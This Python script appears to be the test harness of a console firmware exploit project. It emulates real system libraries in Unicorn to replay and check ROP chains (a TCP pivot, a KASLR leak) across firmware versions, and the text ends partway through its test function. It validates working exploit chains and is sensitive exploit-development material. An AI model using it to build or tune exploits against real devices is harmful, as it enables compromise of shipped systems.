#!/usr/bin/env python3
"""Full ROP chain replay against real .sprx libraries in Unicorn.

Loads the actual .text sections from firmware .sprx files, maps them at
simulated N/LC/LK base addresses, builds and executes all exploit ROP
chains, and verifies correctness by intercepting syscalls and PLT calls.

PLT stubs execute through real GOT resolution — JMPREL relocations are
parsed and GOT entries are populated with the resolved function addresses.
This catches wrong PLT offsets: if a PLT stub points to the wrong GOT
slot, the jmp will land at an unexpected address and the test fails.

Usage:
    python3 tools/replay_chain.py 13.20              # test one firmware
    python3 tools/replay_chain.py 12.70 13.20 13.60  # test multiple
    python3 tools/replay_chain.py                     # test all supported
"""
import csv
import os
import struct
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

try:
    from unicorn import Uc, UcError, UC_ARCH_X86, UC_MODE_64
    from unicorn import UC_HOOK_CODE, UC_HOOK_MEM_READ_UNMAPPED
    from unicorn import UC_HOOK_MEM_WRITE_UNMAPPED, UC_HOOK_MEM_FETCH_UNMAPPED
    from unicorn.x86_const import *
except ImportError:
    print('pip install unicorn')
    sys.exit(1)

from offsets import SCENET, LC_GADGETS, LK_WRAPPERS, KERNEL, get_fw

FIRMWARE_DIR = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), 'firmware')
NIDS_PATH = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), 'scratch', 'nids.csv')
PAGE = 0x4000

N_BASE  = 0x800000000
LC_BASE = 0x810000000
LK_BASE = 0x820000000


def _load_nids():
    """Load NID database from scratch/nids.csv."""
    nids = {}
    if not os.path.exists(NIDS_PATH):
        return nids
    with open(NIDS_PATH) as f:
        for row in csv.DictReader(f):
            nids[row['nid']] = row['name']
    return nids

_NID_DB = None
def get_nid_db():
    global _NID_DB
    if _NID_DB is None:
        _NID_DB = _load_nids()
    return _NID_DB


def parse_sprx_text(data):
    """Extract the .text segment from an SPRX ELF."""
    if data[:4] != b'\x7fELF':
        return None, 0, 0
    e_phoff = struct.unpack_from('<Q', data, 32)[0]
    e_phentsize = struct.unpack_from('<H', data, 54)[0]
    e_phnum = struct.unpack_from('<H', data, 56)[0]

    for i in range(e_phnum):
        off = e_phoff + i * e_phentsize
        p_type = struct.unpack_from('<I', data, off)[0]
        if p_type == 1:  # PT_LOAD
            p_offset = struct.unpack_from('<Q', data, off + 8)[0]
            p_vaddr = struct.unpack_from('<Q', data, off + 16)[0]
            p_filesz = struct.unpack_from('<Q', data, off + 32)[0]
            p_memsz = struct.unpack_from('<Q', data, off + 40)[0]
            p_flags = struct.unpack_from('<I', data, off + 4)[0]
            if p_flags & 1:  # PF_X
                text_data = data[p_offset:p_offset + p_filesz]
                return text_data, p_vaddr, p_memsz
    return None, 0, 0


def parse_sprx_segments(data):
    """Extract all PT_LOAD segments: [(vaddr, file_offset, filesz, memsz, flags), ...]."""
    if data[:4] != b'\x7fELF':
        return []
    e_phoff = struct.unpack_from('<Q', data, 32)[0]
    e_phentsize = struct.unpack_from('<H', data, 54)[0]
    e_phnum = struct.unpack_from('<H', data, 56)[0]
    segments = []
    for i in range(e_phnum):
        off = e_phoff + i * e_phentsize
        p_type = struct.unpack_from('<I', data, off)[0]
        if p_type == 1:  # PT_LOAD
            p_flags = struct.unpack_from('<I', data, off + 4)[0]
            p_offset = struct.unpack_from('<Q', data, off + 8)[0]
            p_vaddr = struct.unpack_from('<Q', data, off + 16)[0]
            p_filesz = struct.unpack_from('<Q', data, off + 32)[0]
            p_memsz = struct.unpack_from('<Q', data, off + 40)[0]
            segments.append((p_vaddr, p_offset, p_filesz, p_memsz, p_flags))
    return segments


def parse_sprx_jmprel(data):
    """Parse JMPREL relocations: [(got_va, nid_string), ...].

    Each entry maps a GOT slot VA to the NID (symbol name before #lib suffix)
    that the dynamic linker would resolve into it.
    """
    if data[:4] != b'\x7fELF':
        return []
    e_phoff = struct.unpack_from('<Q', data, 32)[0]
    e_phentsize = struct.unpack_from('<H', data, 54)[0]
    e_phnum = struct.unpack_from('<H', data, 56)[0]

    loads = []
    dyn_off = dyn_size = 0
    for i in range(e_phnum):
        off = e_phoff + i * e_phentsize
        p_type = struct.unpack_from('<I', data, off)[0]
        p_offset = struct.unpack_from('<Q', data, off + 8)[0]
        p_vaddr = struct.unpack_from('<Q', data, off + 16)[0]
        p_filesz = struct.unpack_from('<Q', data, off + 32)[0]
        loads.append((p_vaddr, p_offset, p_filesz))
        if p_type == 2:  # PT_DYNAMIC
            dyn_off, dyn_size = p_offset, p_filesz

    if not dyn_off:
        return []

    def va_to_file(va):
        for v, o, s in loads:
            if v <= va < v + s:
                return o + (va - v)
        return None

    jmprel_va = jmprel_sz = symtab_va = strtab_va = 0
    for i in range(0, dyn_size, 16):
        tag = struct.unpack_from('<Q', data, dyn_off + i)[0]
        val = struct.unpack_from('<Q', data, dyn_off + i + 8)[0]
        if tag == 23:   jmprel_va = val   # DT_JMPREL
        elif tag == 2:  jmprel_sz = val   # DT_PLTRELSZ
        elif tag == 6:  symtab_va = val   # DT_SYMTAB
        elif tag == 5:  strtab_va = val   # DT_STRTAB
        elif tag == 0:  break

    if not all([jmprel_va, symtab_va, strtab_va]):
        return []

    jf = va_to_file(jmprel_va)
    sf = va_to_file(symtab_va)
    tf = va_to_file(strtab_va)
    if not all([jf, sf, tf]):
        return []

    result = []
    for i in range(0, jmprel_sz, 24):
        r_offset = struct.unpack_from('<Q', data, jf + i)[0]      # GOT slot VA
        r_info = struct.unpack_from('<Q', data, jf + i + 8)[0]
        sym_idx = r_info >> 32
        st_name = struct.unpack_from('<I', data, sf + sym_idx * 24)[0]
        noff = tf + st_name
        end = data.index(0, noff)
        name = data[noff:end].decode('ascii', errors='replace')
        nid = name.split('#')[0]
        result.append((r_offset, nid))
    return result


def align_up(v, a=PAGE):
    return (v + a - 1) & ~(a - 1)


class ReplayResult:
    def __init__(self):
        self.ok = False
        self.steps = 0
        self.error = None
        self.last_rip = 0
        self.last_rsp = 0
        self.syscalls = []
        self.plt_calls = []
        self.notifications = []
        self.arg_warnings = []


class ChainReplayer:
    """Replay ROP chains against real .sprx .text sections.

    PLT stubs stay intact and execute through resolved GOT entries.
    If a PLT offset is wrong, the GOT jmp lands at an unexpected address
    and the test fails — catching PLT misidentification errors.
    """

    def __init__(self, fw_version, verbose=False):
        self.fw = fw_version
        self.verbose = verbose
        self.sn = get_fw(SCENET, fw_version)
        self.lc_off = get_fw(LC_GADGETS, fw_version)
        self.lk_off = get_fw(LK_WRAPPERS, fw_version)

        fw_dir = os.path.join(FIRMWARE_DIR, fw_version)
        self.libs = {}
        for name, fname, base in [
            ('N', 'libSceNet.sprx', N_BASE),
            ('LC', 'libSceLibcInternal.sprx', LC_BASE),
            ('LK', 'libkernel_sys.sprx', LK_BASE),
        ]:
            path = os.path.join(fw_dir, fname)
            if not os.path.exists(path):
                raise FileNotFoundError(f'{fw_version}: {fname} not found in {fw_dir}')
            with open(path, 'rb') as f:
                raw = f.read()
            text, vaddr, memsz = parse_sprx_text(raw)
            if text is None:
                raise ValueError(f'{fw_version}: {fname} has no executable segment')
            self.libs[name] = {
                'text': text, 'vaddr': vaddr, 'memsz': memsz, 'base': base,
                'raw': raw,
            }

        self._max_steps = 100000

    def _resolve_got(self, mu, STOP):
        """Resolve GOT entries for libSceNet PLT stubs via JMPREL relocations.

        For each PLT function in SCENET, decodes the PLT stub's ff 25 disp32
        to find which GOT slot it references, then writes a unique handler
        stub address into that GOT slot. The handler stub is a ret at a unique
        address registered in known_funcs for interception.

        Returns: dict mapping handler_addr → plt_name for registration in known_funcs.
        """
        raw = self.libs['N']['raw']
        text_segs = [s for s in parse_sprx_segments(raw) if s[4] & 1]
        if not text_segs:
            return {}
        text_vaddr, text_foff, text_fsz, _, _ = text_segs[0]

        plt_funcs = [
            'plt_memcpy', 'plt_socketex', 'plt_bind', 'plt_listen', 'plt_accept',
            'plt_ioctl', 'plt_read', 'plt_usleep',
            'plt_pthread_create', 'plt_pthread_join', 'plt_pthread_mutex_unlock',
        ]

        # Allocate handler stubs at a dedicated region
        HANDLER_BASE = 0x7FFF00010000
        self._map_region(HANDLER_BASE, PAGE)
        handler_map = {}  # handler_addr → plt_name
        handler_idx = 0

        for plt_key in plt_funcs:
            if plt_key not in self.sn:
                continue
            plt_va = self.sn[plt_key]
            foff = text_foff + (plt_va - text_vaddr)
            if foff + 6 > len(raw) or foff < 0:
                continue
            if raw[foff:foff+2] != b'\xff\x25':
                continue
            disp = struct.unpack_from('<i', raw, foff + 2)[0]
            got_va = plt_va + 6 + disp
            got_addr = N_BASE + got_va

            # Create a handler stub (just a ret) at a unique address
            handler_addr = HANDLER_BASE + handler_idx * 16
            mu.mem_write(handler_addr, b'\xc3')  # ret
            handler_map[handler_addr] = plt_key
            handler_idx += 1

            # Write handler address into the GOT slot
            self._map_region(got_addr, 8)
            mu.mem_write(got_addr, struct.pack('<Q', handler_addr))

        # For remaining GOT entries not covered by PLT funcs, point to STOP
        jmprel = parse_sprx_jmprel(raw)
        plt_got_vas = set()
        for plt_key in plt_funcs:
            if plt_key not in self.sn:
                continue
            plt_va = self.sn[plt_key]
            foff = text_foff + (plt_va - text_vaddr)
            if foff + 6 > len(raw) or foff < 0:
                continue
            if raw[foff:foff+2] != b'\xff\x25':
                continue
            disp = struct.unpack_from('<i', raw, foff + 2)[0]
            plt_got_vas.add(plt_va + 6 + disp)

        for got_va, nid in jmprel:
            if got_va in plt_got_vas:
                continue  # already resolved above
            got_addr = N_BASE + got_va
            self._map_region(got_addr, 8)
            # Resolve to a ret stub so it doesn't crash if called
            handler_addr = HANDLER_BASE + handler_idx * 16
            mu.mem_write(handler_addr, b'\xc3')
            mu.mem_write(got_addr, struct.pack('<Q', handler_addr))
            handler_idx += 1

        return handler_map

    def _setup_emu(self):
        mu = Uc(UC_ARCH_X86, UC_MODE_64)
        self._mapped = set()
        self.mu = mu

        # Map and load text segments for all libraries
        for name, lib in self.libs.items():
            base = lib['base']
            text = lib['text']
            vaddr = lib['vaddr']
            size = align_up(len(text) + vaddr)
            mu.mem_map(base, size)
            mu.mem_write(base + vaddr, text)
            self._mapped.add((base, size))

        # Load data segments for libSceNet so the GOT/PLT resolution works
        raw_n = self.libs['N']['raw']
        for seg_vaddr, seg_foff, seg_fsz, seg_msz, seg_flags in parse_sprx_segments(raw_n):
            if seg_flags & 1:
                continue  # skip text, already loaded
            addr = N_BASE + seg_vaddr
            self._map_region(addr, seg_msz)
            seg_data = raw_n[seg_foff:seg_foff + seg_fsz]
            try:
                mu.mem_write(addr, seg_data)
            except UcError:
                pass

        STOP = 0x7FFF00000000
        self._map_region(STOP, PAGE)
        mu.mem_write(STOP, b'\xf4')  # hlt

        # Resolve GOT entries: each PLT stub's GOT slot gets a unique handler
        # stub address. _resolve_got returns handler_addr → plt_name mapping.
        self._got_handlers = self._resolve_got(mu, STOP)

        return mu

    def _map_region(self, addr, size):
        base = addr & ~(PAGE - 1)
        end = align_up(addr + size)
        for page in range(base, end, PAGE):
            already = False
            for (mbase, msize) in self._mapped:
                if mbase <= page < mbase + msize:
                    already = True
                    break
            if not already:
                try:
                    self.mu.mem_map(page, PAGE)
                    self._mapped.add((page, PAGE))
                except UcError:
                    pass

    def run_chain(self, chain_bytes, base_addr, label='chain', start_rsp=None,
                   sim_recvfrom_data=None):
        """Execute a chain and return ReplayResult."""
        mu = self._setup_emu()
        result = ReplayResult()
        if sim_recvfrom_data:
            result._recvfrom_data = sim_recvfrom_data

        self._map_region(base_addr, len(chain_bytes) + 0x10000)
        mu.mem_write(base_addr, chain_bytes)

        # Map data sections (BSS/globals referenced by ROP)
        sn = self.sn
        data_regions = set()
        for key in ['buf_recv', 'buf_hdr', 'data_start', 'timer_mgr', 'session_head',
                     'got_memset', 'got_close', 'sync_obj_ptr', 'pool_start']:
            if key in sn:
                data_regions.add((sn[key] >> 12) << 12)  # page-align
        data_regions.update([0x50000, 0x8B000, 0x51000])  # BSS unlink artifacts
        for page in sorted(data_regions):
            self._map_region(N_BASE + page, 0x2000)

        # Write a fake conn_fd
        conn_fd_addr = N_BASE + self.sn['buf_recv'] + 0x1000
        self._map_region(conn_fd_addr, 8)
        mu.mem_write(conn_fd_addr, struct.pack('<Q', 42))

        # Default: wrap() header has [+0x38]=new_rsp → +0x48, chain at +0x50.
        # start_rsp overrides for non-wrap() chains (e.g. TCP pivot).
        chain_start = start_rsp if start_rsp is not None else base_addr + 0x50
        mu.reg_write(UC_X86_REG_RSP, chain_start)
        mu.reg_write(UC_X86_REG_RBP, 0)

        STOP = 0x7FFF00000000

        step = [0]
        stopped = [False]

        known_funcs = {}
        # PLT stubs execute through GOT → handler stubs (ret at unique addrs).
        # Register the handler stubs for interception, NOT the PLT addresses.
        plt_addrs = set()
        for handler_addr, plt_name in self._got_handlers.items():
            known_funcs[handler_addr] = plt_name
        for name in ['plt_memcpy', 'plt_socketex', 'plt_bind', 'plt_listen',
                     'plt_accept', 'plt_ioctl', 'plt_read', 'plt_usleep',
                     'plt_pthread_create', 'plt_pthread_join']:
            if name in self.sn:
                plt_addrs.add(N_BASE + self.sn[name])

        known_funcs[N_BASE + self.sn['sendnotif']] = 'sendnotif'
        for fn in ['signal_eventloop', 'thread_exit', 'sync_signal']:
            if fn in self.sn:
                known_funcs[N_BASE + self.sn[fn]] = fn

        # LK syscall wrappers
        for name in ['read', 'write', 'close', 'getpid', 'socket', 'socketpair',
                      'pipe2', 'mmap', 'setsockopt', 'connect', 'sendmsg',
                      'recvfrom', 'fcntl', 'sysctlbyname', '__sysctl',
                      'aio_submit_read', 'aio_multi_wait', 'aio_multi_poll',
                      'aio_multi_cancel', 'jitshm_create']:
            if name in self.lk_off:
                known_funcs[LK_BASE + self.lk_off[name]] = f'lk_{name}'

        intercepted = set()

        # Also register LK syscall stubs we might have missed
        for name in ['read', 'write', 'close', 'getpid', 'socket', 'socketpair',
                      'pipe2', 'mmap', 'setsockopt', 'connect', 'sendmsg',
                      'recvfrom', 'fcntl', '__sysctl',
                      'aio_submit_cmd', 'aio_multi_wait', 'aio_multi_poll',
                      'aio_multi_cancel', 'aio_multi_delete',
                      'jitshm_create', 'jitshm_alias']:
            if name in self.lk_off:
                addr = LK_BASE + self.lk_off[name]
                if addr not in known_funcs:
                    known_funcs[addr] = f'lk_{name}'

        # Patch non-PLT intercept targets to RET.
        # PLT stubs stay intact — they execute jmp [GOT] through resolved entries.
        for addr in known_funcs:
            if addr in plt_addrs:
                continue  # don't patch PLT stubs
            try:
                mu.mem_write(addr, b'\xc3')  # ret
            except UcError:
                self._map_region(addr, 2)
                try:
                    mu.mem_write(addr, b'\xc3')
                except UcError:
                    pass

        def _read_args(uc):
            return {
                'rdi': uc.reg_read(UC_X86_REG_RDI),
                'rsi': uc.reg_read(UC_X86_REG_RSI),
                'rdx': uc.reg_read(UC_X86_REG_RDX),
                'rcx': uc.reg_read(UC_X86_REG_RCX),
                'r8':  uc.reg_read(UC_X86_REG_R8),
                'r9':  uc.reg_read(UC_X86_REG_R9),
            }

        def _warn(msg):
            result.arg_warnings.append(msg)

        def _check_ptr(name, arg_name, val):
            if val == 0:
                return  # NULL is often valid
            if val > 0xFFFF000000000000 or (0x1000 < val < N_BASE):
                _warn(f'{name}: {arg_name}=0x{val:x} looks like garbage')

        def _check_fd(name, arg_name, val):
            if val > 0xFFFF:
                _warn(f'{name}: {arg_name}=0x{val:x} not a valid fd')

        def _check_small(name, arg_name, val, max_val):
            if val > max_val:
                _warn(f'{name}: {arg_name}=0x{val:x} exceeds {max_val}')

        AF_ROUTE = 17; SOCK_RAW = 3
        MSG_WAITALL = 0x40; FIONBIO = 0x8004667E

        # Simulated fd table: tracks fds returned by socket/socketpair/accept
        next_fd = [10]  # start at 10 to avoid confusion with stdin/out/err
        open_fds = set()

        def _alloc_fd():
            fd = next_fd[0]
            next_fd[0] += 1
            open_fds.add(fd)
            return fd

        def _check_known_fd(name, arg_name, val):
            """Check fd is one we allocated (not just range-valid)."""
            if val > 0xFFFF:
                _warn(f'{name}: {arg_name}=0x{val:x} not a valid fd')
            elif open_fds and val not in open_fds and val != 42:
                # 42 is the fake conn_fd written into memory by the test harness
                _warn(f'{name}: {arg_name}={val} not a known open fd (open: {sorted(open_fds)})')

        def _validate_call(name, uc):
            a = _read_args(uc)
            if name == 'lk_socket':
                if a['rdi'] != AF_ROUTE:
                    _warn(f'socket: domain={a["rdi"]} expected {AF_ROUTE} (AF_ROUTE)')
                if a['rsi'] != SOCK_RAW:
                    _warn(f'socket: type={a["rsi"]} expected {SOCK_RAW} (SOCK_RAW)')
            elif name == 'lk_write':
                _check_known_fd('write', 'fd', a['rdi'])
                _check_ptr('write', 'buf', a['rsi'])
                _check_small('write', 'len', a['rdx'], 0x10000)
            elif name == 'lk_read':
                _check_known_fd('read', 'fd', a['rdi'])
                _check_ptr('read', 'buf', a['rsi'])
                _check_small('read', 'len', a['rdx'], 0x100000)
            elif name == 'lk_close':
                _check_fd('close', 'fd', a['rdi'])
            elif name == 'lk_sendmsg':
                _check_known_fd('sendmsg', 'fd', a['rdi'])
                _check_ptr('sendmsg', 'msg', a['rsi'])
            elif name == 'lk_recvfrom':
                _check_known_fd('recvfrom', 'fd', a['rdi'])
                _check_ptr('recvfrom', 'buf', a['rsi'])
                _check_small('recvfrom', 'len', a['rdx'], 0x100000)
                if a['r8'] != 0:
                    _check_ptr('recvfrom', 'from(r8)', a['r8'])
            elif name == 'lk_setsockopt':
                _check_known_fd('setsockopt', 'fd', a['rdi'])
            elif name == 'lk_connect':
                _check_known_fd('connect', 'fd', a['rdi'])
                _check_ptr('connect', 'addr', a['rsi'])
            elif name == 'lk_fcntl':
                _check_known_fd('fcntl', 'fd', a['rdi'])
            elif name == 'lk_sysctlbyname':
                _check_ptr('sysctlbyname', 'name', a['rdi'])
            elif name == 'plt_memcpy':
                _check_ptr('memcpy', 'dst', a['rdi'])
                _check_ptr('memcpy', 'src', a['rsi'])
                _check_small('memcpy', 'n', a['rdx'], 0x10000)
            elif name == 'sendnotif':
                _check_ptr('sendnotif', 'msg', a['rdi'])
                # Verify the notification string is readable ASCII
                try:
                    raw = bytes(uc.mem_read(a['rdi'], 64))
                    nul = raw.index(0)
                    text = raw[:nul].decode('ascii')
                    if not text.isprintable():
                        _warn(f'sendnotif: msg at 0x{a["rdi"]:x} not printable: {raw[:16].hex()}')
                except (UcError, ValueError):
                    _warn(f'sendnotif: msg at 0x{a["rdi"]:x} unreadable or no NUL terminator')

        def hook_code(uc, address, size, user_data):
            step[0] += 1
            if step[0] > self._max_steps:
                uc.emu_stop()
                result.error = f'max steps ({self._max_steps}) exceeded'
                stopped[0] = True
                return

            if address in known_funcs:
                name = known_funcs[address]
                _validate_call(name, uc)

                if name.startswith('lk_'):
                    result.syscalls.append(name[3:])
                    # Simulate return values for fd-producing syscalls
                    if name in ('lk_socket', 'lk_accept'):
                        fd = _alloc_fd()
                        uc.reg_write(UC_X86_REG_RAX, fd)
                    elif name == 'lk_socketpair':
                        fd1, fd2 = _alloc_fd(), _alloc_fd()
                        # socketpair writes fds to [rcx] (4th arg = int sv[2])
                        rcx = uc.reg_read(UC_X86_REG_RCX)
                        try:
                            uc.mem_write(rcx, struct.pack('<ii', fd1, fd2))
                        except UcError:
                            pass
                        uc.reg_write(UC_X86_REG_RAX, 0)
                    elif name == 'lk_pipe2':
                        fd1, fd2 = _alloc_fd(), _alloc_fd()
                        rdi = uc.reg_read(UC_X86_REG_RDI)
                        try:
                            uc.mem_write(rdi, struct.pack('<ii', fd1, fd2))
                        except UcError:
                            pass
                        uc.reg_write(UC_X86_REG_RAX, 0)
                    elif name == 'lk_close':
                        fd_val = uc.reg_read(UC_X86_REG_RDI)
                        open_fds.discard(fd_val)
                        uc.reg_write(UC_X86_REG_RAX, 0)
                    elif name == 'lk_mmap':
                        size = uc.reg_read(UC_X86_REG_RSI)
                        prot = uc.reg_read(UC_X86_REG_RDX)
                        flags = uc.reg_read(UC_X86_REG_R10)
                        mmap_addr = getattr(result, '_next_mmap', 0x900000000)
                        result._next_mmap = mmap_addr + max(size, PAGE)
                        self._map_region(mmap_addr, size)
                        uc.reg_write(UC_X86_REG_RAX, mmap_addr)
                        result.syscalls[-1] = f'mmap(sz=0x{size:x},prot={prot},flags=0x{flags:x})→0x{mmap_addr:x}'
                    elif name == 'lk_recvfrom':
                        buf = uc.reg_read(UC_X86_REG_RSI)
                        nbytes = uc.reg_read(UC_X86_REG_RDX)
                        flags = uc.reg_read(UC_X86_REG_R10)
                        sim_data = getattr(result, '_recvfrom_data', None)
                        if sim_data and len(sim_data) >= nbytes:
                            uc.mem_write(buf, sim_data[:nbytes])
                            result._recvfrom_data = sim_data[nbytes:]
                        elif nbytes <= 8:
                            uc.mem_write(buf, b'\x00' * nbytes)
                        uc.reg_write(UC_X86_REG_RAX, nbytes)
                    elif name in ('lk_write', 'lk_read'):
                        # Return the requested byte count (success)
                        nbytes = uc.reg_read(UC_X86_REG_RDX)
                        uc.reg_write(UC_X86_REG_RAX, nbytes)
                    else:
                        uc.reg_write(UC_X86_REG_RAX, 0)
                elif name == 'sendnotif':
                    rdi = uc.reg_read(UC_X86_REG_RDI)
                    result.notifications.append(rdi)
                    uc.reg_write(UC_X86_REG_RAX, 0)
                elif name == 'plt_socketex':
                    r8 = uc.reg_read(UC_X86_REG_R8)
                    if r8 != 0 and r8 > 0xFFFF:
                        _warn(f'socketex: R8(flags)=0x{r8:x} not zero — garbage flags')
                    fd = _alloc_fd()
                    uc.reg_write(UC_X86_REG_RAX, fd)
                    result.plt_calls.append(name)
                elif name == 'plt_accept':
                    _check_known_fd('accept', 'fd', uc.reg_read(UC_X86_REG_RDI))
                    fd = _alloc_fd()
                    uc.reg_write(UC_X86_REG_RAX, fd)
                    result.plt_calls.append(name)
                elif name in ('plt_bind', 'plt_listen', 'plt_ioctl'):
                    _check_known_fd(name, 'fd', uc.reg_read(UC_X86_REG_RDI))
                    uc.reg_write(UC_X86_REG_RAX, 0)
                    result.plt_calls.append(name)
                elif name == 'plt_read':
                    _check_known_fd('read', 'fd', uc.reg_read(UC_X86_REG_RDI))
                    nbytes = uc.reg_read(UC_X86_REG_RDX)
                    uc.reg_write(UC_X86_REG_RAX, nbytes)
                    result.plt_calls.append(name)
                elif name == 'plt_memcpy':
                    dst = uc.reg_read(UC_X86_REG_RDI)
                    src = uc.reg_read(UC_X86_REG_RSI)
                    n = uc.reg_read(UC_X86_REG_RDX)
                    if n < 0x10000:
                        try:
                            data = bytes(uc.mem_read(src, n))
                            self._map_region(dst, n)
                            uc.mem_write(dst, data)
                        except UcError:
                            pass
                    uc.reg_write(UC_X86_REG_RAX, dst)
                    result.plt_calls.append(name)
                elif 'usleep' in name:
                    result.plt_calls.append(name)
                    uc.reg_write(UC_X86_REG_RAX, 0)
                else:
                    result.plt_calls.append(name)
                    uc.reg_write(UC_X86_REG_RAX, 0)

                if address not in intercepted:
                    intercepted.add(address)
                    if self.verbose:
                        print(f'    [{step[0]:5d}] {name}')

            if address == STOP:
                uc.emu_stop()
                stopped[0] = True

        def hook_mem_invalid(uc, access, address, size, value, user_data):
            rip = uc.reg_read(UC_X86_REG_RIP)
            # Auto-map and continue for all data accesses (read/write unmapped)
            # access: 16=READ_UNMAPPED, 17=WRITE_UNMAPPED, 19=FETCH_UNMAPPED, 20=WRITE_PROT
            if access != 19:  # anything except instruction fetch from unmapped
                try:
                    self._map_region(address, PAGE)
                    return True
                except Exception:
                    pass
            result.error = (f'memory fault at 0x{address:x} (access={access}, '
                           f'RIP=0x{rip:x})')
            result.last_rip = rip
            result.last_rsp = uc.reg_read(UC_X86_REG_RSP)
            uc.emu_stop()
            return False

        def hook_syscall(uc, user_data):
            sysno = uc.reg_read(UC_X86_REG_RAX)
            rdi = uc.reg_read(UC_X86_REG_RDI)
            rsi = uc.reg_read(UC_X86_REG_RSI)
            rdx = uc.reg_read(UC_X86_REG_RDX)
            r10 = uc.reg_read(UC_X86_REG_R10)
            r8  = uc.reg_read(UC_X86_REG_R8)
            if sysno == 0x1D:  # SYS_recvfrom
                result.syscalls.append('recvfrom')
                if rdi not in (0, 42):
                    _check_known_fd('recvfrom(raw)', 'fd', rdi)
                elif rdi == 0:
                    _warn(f'recvfrom(raw): fd=0 (memcpy may not have populated fd slot)')
                _check_ptr('recvfrom(raw)', 'buf', rsi)
                if r8 != 0:
                    _check_ptr('recvfrom(raw)', 'from(r8)', r8)
                sim = getattr(result, '_recvfrom_data', None)
                if sim and len(sim) >= rdx:
                    try:
                        uc.mem_write(rsi, sim[:rdx])
                        result._recvfrom_data = sim[rdx:]
                    except UcError:
                        self._map_region(rsi, rdx)
                        uc.mem_write(rsi, sim[:rdx])
                elif rdx <= 0x10000:
                    self._map_region(rsi, rdx)
                uc.reg_write(UC_X86_REG_RAX, rdx)
            elif sysno == 477:  # SYS_mmap
                size = rsi
                prot = rdx
                flags = r10
                mmap_addr = getattr(result, '_next_mmap', 0x900000000)
                result._next_mmap = mmap_addr + max(size, PAGE)
                self._map_region(mmap_addr, size)
                uc.reg_write(UC_X86_REG_RAX, mmap_addr)
                result.syscalls.append(f'mmap(raw,sz=0x{size:x})→0x{mmap_addr:x}')
            else:
                uc.reg_write(UC_X86_REG_RAX, 0)

        h1 = mu.hook_add(UC_HOOK_CODE, hook_code)
        from unicorn import UC_HOOK_INSN, UC_HOOK_MEM_WRITE_PROT, UC_HOOK_MEM_READ_PROT
        from unicorn.x86_const import UC_X86_INS_SYSCALL
        h_sys = mu.hook_add(UC_HOOK_INSN, hook_syscall, None, 1, 0, UC_X86_INS_SYSCALL)
        h2 = mu.hook_add(UC_HOOK_MEM_READ_UNMAPPED | UC_HOOK_MEM_WRITE_UNMAPPED |
                         UC_HOOK_MEM_FETCH_UNMAPPED | UC_HOOK_MEM_WRITE_PROT |
                         UC_HOOK_MEM_READ_PROT, hook_mem_invalid)

        try:
            BOOT = 0x7FFF00004000
            self._map_region(BOOT, PAGE)
            mu.mem_write(BOOT, b'\xc3')  # ret → pops first gadget
            mu.emu_start(BOOT, STOP, timeout=30 * 1000000)
        except UcError as e:
            if not result.error:
                result.error = str(e)
            result.last_rip = mu.reg_read(UC_X86_REG_RIP)
            result.last_rsp = mu.reg_read(UC_X86_REG_RSP)

        result.last_rip = mu.reg_read(UC_X86_REG_RIP)
        result.last_rsp = mu.reg_read(UC_X86_REG_RSP)
        result.steps = step[0]

        if not result.error:
            result.ok = True

        mu.hook_del(h1)
        mu.hook_del(h_sys)
        mu.hook_del(h2)
        return result


def test_firmware(fw, verbose=False):
    """Build and replay all exploit chains for a firmware version."""
    import importlib
    import rop as _rop
    _rop.set_firmware(fw)
    from rop import Rop, wrap, N_SENDNOTIF

    # Reload chain modules so they pick up the current firmware's rop globals
    for mod_name in ['kaslr_leak', 'chains.relapse', 'chains.relapse_stages']:
        if mod_name in sys.modules:
            importlib.reload(sys.modules[mod_name])

    sn = get_fw(SCENET, fw)
    ko = KERNEL.get(fw)

    print(f'\n  {fw}: loading libraries...')
    try:
        replayer = ChainReplayer(fw, verbose=verbose)
    except (FileNotFoundError, ValueError) as e:
        print(f'  {fw}: {e}')
        return None

    BUF = N_BASE + sn['buf_recv']
    CONN_FD = BUF + 0x1000
    PAYLOAD_DEST = BUF + 0x40000
    passed = 0
    failed = 0
    all_warnings = []

    def _report_warnings(result, chain_name):
        if result.arg_warnings:
            for w in result.arg_warnings:
                print(f'      WARN {chain_name}: {w}')
            all_warnings.extend(result.arg_warnings)

    # Test 0: TCP pivot chain (socketex → bind → listen → accept → read → pivot)
    import exploit as _exploit
    _exploit._load_exploit_offsets(fw)
    lc = get_fw(LC_GADGETS, fw)
    if True:
        DS_OFF = 0x300
        cid = b'\x00\x01\x00\x01' + b'\x00' * 10
        iaid = struct.pack('>I', 1)
        pivot_pkt = _exploit.craft_rop_overwrite(
            N_BASE, LC_BASE, LK_BASE, 0, 236, 244,
            b'\xaa\xbb\xcc', cid, iaid)
        rop_start = BUF + DS_OFF + 0x214
        result0 = replayer.run_chain(pivot_pkt, BUF, 'tcp_pivot',
                                      start_rsp=rop_start + 8)
        # Chain ends with pivot into BUF (where KASLR leak would be loaded via read)
        # — expected memory fault since no payload is loaded there
        pivot_fault = (result0.error and 'memory fault' in result0.error and
                       result0.steps > 20)
        expected_calls = {'plt_socketex', 'plt_ioctl', 'plt_bind', 'plt_listen',
                          'plt_accept', 'plt_read'}
        missing = expected_calls - set(result0.plt_calls)
        if missing:
            result0.arg_warnings.append(f'missing PLT calls: {missing}')
        if result0.error and not pivot_fault:
            print(f'    FAIL tcp_pivot: {result0.error}')
            print(f'         RIP=0x{result0.last_rip:x} RSP=0x{result0.last_rsp:x}')
            failed += 1
        else:
            status = 'PASS' if not pivot_fault else 'PASS (pivot to empty payload — expected)'
            print(f'    {status} tcp_pivot: {result0.steps} steps, '
                  f'{len(result0.plt_calls)} PLT calls')
            _report_warnings(result0, 'tcp_pivot')
            if missing:
                failed += 1
            else:
                passed += 1

    # Test 1: KASLR leak chain
    from kaslr_leak import build_kaslr_leak
    chain = build_kaslr_leak(N_BASE, LC_BASE, LK_BASE, BUF + 0x50, CONN_FD, PAYLOAD_DEST)
    KASLR_BUDGET = 1280
    if len(chain) > KASLR_BUDGET:
        all_warnings.append(f'kaslr_leak: chain is {len(chain)} bytes, exceeds {KASLR_BUDGET} byte budget')
        print(f'      WARN kaslr_leak: {len(chain)} bytes exceeds {KASLR_BUDGET} byte budget')
    payload = wrap(chain, BUF)
    result = replayer.run_chain(payload, BUF, 'kaslr_leak')
    # kaslr_leak ends with a pivot to payload_dest (empty) — expected to fault there
    pivot_fault = (result.error and 'memory fault' in result.error and
                   result.steps > 50)
